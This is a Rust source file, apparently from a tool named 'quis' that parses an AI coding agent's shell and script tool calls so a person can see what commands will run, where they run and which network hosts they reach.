fn arguments(item: &Value) -> Option<Map<String, Value>> {
    serde_json::from_str(item["arguments"].as_str()?).ok()
}

/// What will run, for a person: the command or the script, else the call's arguments.
fn written(item: &Value, tool: &Tool) -> String {
    let args = || arguments(item).unwrap_or_default();
    let words = |v: &Value| v.as_array().into_iter().flatten().filter_map(Value::as_str).collect::<Vec<_>>().join(" ");
    let text = match tool {
        Tool::Shell("exec_command") => args().get("cmd").and_then(Value::as_str).map(String::from),
        Tool::Shell("shell_command") => args().get("command").and_then(Value::as_str).map(String::from),
        Tool::Shell("shell") => args().get("command").map(words),
        Tool::Shell(_) => Some(words(&item["action"]["command"])),
        _ => item["input"].as_str().map(String::from),
    };
    text.unwrap_or_else(|| item["arguments"].as_str().unwrap_or_default().to_string())
}

/// The commands that a call runs, each with the folder it runs in where the call names one.
struct Ran {
    commands: Vec<(String, Option<String>)>,
    /// Code mode's script was read whole: these are all.
    known: bool,
}

impl Ran {
    fn of(item: &Value, tool: &Tool) -> Ran {
        let one = |args: &Map<String, Value>, key: &str| {
            let folder = args.get("workdir").or(args.get("working_directory")).and_then(Value::as_str).map(String::from);
            let command = match args.get(key)? {
                Value::String(command) => command.clone(),
                Value::Array(words) => {
                    let words: Vec<&str> = words.iter().filter_map(Value::as_str).collect();
                    match words[..] {
                        [_, flag, command] if flag.starts_with('-') && flag.ends_with('c') => command.to_string(),
                        _ => words.iter().map(|w| format!("'{}'", w.replace('\'', "'\\''"))).collect::<Vec<_>>().join(" "),
                    }
                }
                _ => return None,
            };
            Some((command, folder))
        };
        let mut known = false;
        let commands = match tool {
            Tool::Shell("exec_command") => arguments(item).and_then(|args| one(&args, "cmd")).into_iter().collect(),
            Tool::Shell("local_shell") => item["action"].as_object().and_then(|action| one(action, "command")).into_iter().collect(),
            Tool::Shell(_) => arguments(item).and_then(|args| one(&args, "command")).into_iter().collect(),
            Tool::Script => {
                let script = item["input"].as_str().unwrap_or_default();
                match script::commands(script) {
                    Some(all) => {
                        known = true;
                        all.iter().filter_map(|args| one(args, "cmd")).collect()
                    }
                    // Whatever stands in quotes may be a command.
                    None => takes::strings_of(script).into_iter().map(|text| (text, None)).collect(),
                }
            }
            _ => Vec::new(),
        };
        Ran { commands, known }
    }
}

/// Look at a call as it will run: `real` has the real values in it. `known`: a script's commands are all it does.
fn seen(item: &Value, real: &Value, tool: &Tool, known: bool) -> Seen {
    let look = match tool {
        Tool::Shell(kind) => shell_look(kind, real),
        Tool::Script if known => {
            let script = real["input"].as_str().unwrap_or_default();
            script::commands(script).map(|all| together(all.iter().map(|args| command_look("cmd", args)).collect()))
        }
        _ => None,
    };
    let look = look.unwrap_or_else(|| unknown(&texts(real).join("\n")));
    Seen { look, thing: thing_of(tool), text: written(item, tool) }
}

/// A call quis can't read: only the addresses found in it, for the person.
fn unknown(text: &str) -> Look {
    Look { stays: false, hosts: look(text).hosts, lasting: Lasting::Same }
}

fn shell_look(kind: &str, item: &Value) -> Option<Look> {
    match kind {
        "exec_command" => Some(command_look("cmd", &arguments(item)?)),
        "shell_command" => Some(command_look("command", &arguments(item)?)),
        "shell" => {
            let args = arguments(item)?;
            let known = args.iter().all(|(k, v)| match k.as_str() {
                "workdir" => folder_ok(v),
                k => matches!(k, "command" | "timeout_ms" | "justification" | "sandbox_permissions" | "prefix_rule"),
            });
            words_look(args.get("command")?).filter(|_| known)
        }
        _ => {
            let action = item["action"].as_object()?;
            let known = action.iter().all(|(k, v)| {
                matches!(k.as_str(), "type" | "command" | "timeout_ms") || (k == "working_directory" && folder_ok(v)) || v.is_null() || (k == "env" && v.as_object().is_some_and(Map::is_empty))
            });
            words_look(action.get("command")?).filter(|_| known)
        }
    }
}

/// `["bash", "-lc", "…"]`, or a program and its words.
fn words_look(words: &Value) -> Option<Look> {
    let words: Vec<&str> = words.as_array()?.iter().map(Value::as_str).collect::<Option<_>>()?;
    match words[..] {
        [shell, "-c" | "-lc", command] if is_shell(shell) => Some(look(command)),
        _ if words.iter().any(|w| w.contains('\'')) => None,
        _ => Some(look(&words.iter().map(|w| if w.bytes().all(|b| b.is_ascii_alphanumeric() || b"/._-".contains(&b)) && !w.is_empty() { w.to_string() } else { format!("'{w}'") }).collect::<Vec<_>>().join(" "))),
    }
}

/// `exec_command`'s and `shell_command`'s arguments. `shell` can name a program of the project's own, `environment_id`
/// another computer, and what quis doesn't know here can do anything: then only the addresses are told.
fn command_look(key: &str, args: &Map<String, Value>) -> Look {
    let harmless = |(k, v): (&String, &Value)| match k.as_str() {
        "workdir" => folder_ok(v),
        "yield_time_ms" | "max_output_tokens" | "timeout_ms" | "tty" | "login" | "sandbox_permissions" | "justification" | "prefix_rule" => true,
        "shell" => v.as_str().is_some_and(is_shell),
        k => k == key,
    };
    match args.get(key).and_then(Value::as_str) {
        Some(command) if args.iter().all(harmless) => look(command),
        _ => unknown(&args.values().filter_map(Value::as_str).collect::<Vec<_>>().join("\n")),
    }
}

/// The folder a call names for its command: one that a file may be written into. None is Codex's own.
fn folder_ok(folder: &Value) -> bool {
    folder.is_null() || folder.as_str().is_some_and(is_plain_folder)
}

fn is_shell(shell: &str) -> bool {
    let name = shell.strip_prefix("/bin/").or_else(|| shell.strip_prefix("/usr/bin/")).unwrap_or(shell);
    matches!(name, "sh" | "bash" | "zsh")
}

/// Several commands as one.
fn together(mut all: Vec<Look>) -> Look {
    if all.len() == 1 {
        return all.remove(0);
    }
    let mut hosts: Vec<String> = Vec::new();
    let mut known = true;
    let stays = all.iter().all(|l| l.stays);
    for look in all {
        known &= look.stays || matches!(look.lasting, Lasting::To(_));
        for host in look.hosts {
            if !hosts.contains(&host) {
                hosts.push(host);
            }
        }
    }
    let lasting = if known && !hosts.is_empty() { Lasting::To(hosts.clone()) } else { Lasting::Same };
    Look { stays, hosts, lasting }
}

/// What tells a call from every other: its tool and its arguments, but for how long it may take and what it says of itself.
fn same(item: &Value) -> [u8; 32] {
    let mut call = json!([item["type"], item["namespace"], item["name"], item["input"], item["action"], item["arguments"]]);
    if let Some(mut args) = arguments(item) {
        for key in ["yield_time_ms", "max_output_tokens", "timeout_ms", "justification"] {
            args.remove(key);
        }
        call[5] = Value::Object(args);
    }
    Sha256::digest(call.to_string().as_bytes()).into()
}

#[cfg(test)]
mod tests;
